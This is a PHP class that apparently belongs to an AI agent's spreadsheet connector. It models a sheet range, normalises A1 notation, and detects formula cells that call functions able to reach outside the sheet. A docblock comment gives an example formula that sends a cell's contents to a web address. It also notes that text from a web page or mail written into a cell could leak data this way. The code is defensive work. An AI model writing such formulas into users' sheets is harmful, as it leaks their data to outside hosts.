<?php

declare(strict_types=1);

namespace DDD\Domain\AI\Entities\Connections\Adapters;

use DDD\Domain\Base\Entities\ValueObject;

/**
 * A range of a spreadsheet with its typed values as the user entered them (formulas included): rows of cells, each a
 * string, number, bool or null. Read before a write and compared with what the agent read (a difference refuses).
 */
class AgentConnectionSheetRange extends ValueObject
{
    public string $range = '';
    /** @var array<int, array<int, string|int|float|bool|null>> */
    public array $rows = [];

    /**
     * @var string[] The spreadsheet functions that fetch from or send to an address outside the sheet on their own. A
     * cell is written as the user would enter it (`USER_ENTERED`: a text starting with `=` becomes a formula), so text
     * from a web page or a mail copied into a cell could carry the sheet's data out (`=IMAGE("https://…?"&A1)`).
     */
    public const array EXTERNAL_DATA_FORMULA_FUNCTIONS = ['IMPORTXML', 'IMPORTHTML', 'IMPORTDATA', 'IMPORTFEED', 'IMPORTRANGE', 'IMAGE'];

    /**
     * The first function of {@see EXTERNAL_DATA_FORMULA_FUNCTIONS} a formula cell of the rows calls (upper case), null
     * when none does. A cell is a formula when its text starts with `=` (leading blanks ignored); a text with a leading
     * apostrophe (`'=IMAGE(…)`) stays text and is not counted. Pure.
     *
     * @param array<int|string, mixed> $rows rows of cells as a write sends them
     */
    public static function findExternalDataFormulaFunction(array $rows): ?string
    {
        $functionPattern = '/(?<![A-Z0-9_.])(' . implode('|', static::EXTERNAL_DATA_FORMULA_FUNCTIONS) . ')\s*\(/i';
        foreach ($rows as $row) {
            foreach (is_array($row) ? $row : [$row] as $cell) {
                if (is_string($cell) && str_starts_with(ltrim($cell), '=') && preg_match($functionPattern, $cell, $matches) === 1) {
                    return strtoupper($matches[1]);
                }
            }
        }
        return null;
    }

    public function getFingerprint(): string
    {
        return hash('sha256', (string)json_encode($this->rows));
    }

    /**
     * The A1 notation of a range as one key, the way the provider reads it: `'Sheet1'!A1:C3`, `Sheet1!A1:C3` and
     * `Sheet1!$a$1:$c$3` are the same range. A quoted sheet name loses its quotes (`''` inside is one `'`), the cells
     * lose their `$` and are upper-cased; a range without `!` (a sheet or a named range) only loses its quotes. Only for
     * comparing ranges: the provider is sent the range as the agent wrote it (a name with spaces needs its quotes).
     */
    public static function buildA1ComparisonKey(string $range): string
    {
        $range = trim($range);
        $separatorPosition = strrpos($range, '!');
        $sheetName = $separatorPosition === false ? $range : substr($range, 0, $separatorPosition);
        if (strlen($sheetName) >= 2 && str_starts_with($sheetName, "'") && str_ends_with($sheetName, "'")) {
            $sheetName = str_replace("''", "'", substr($sheetName, 1, -1));
        }
        if ($separatorPosition === false) {
            return $sheetName;
        }
        return $sheetName . '!' . strtoupper(str_replace('$', '', substr($range, $separatorPosition + 1)));
    }
}
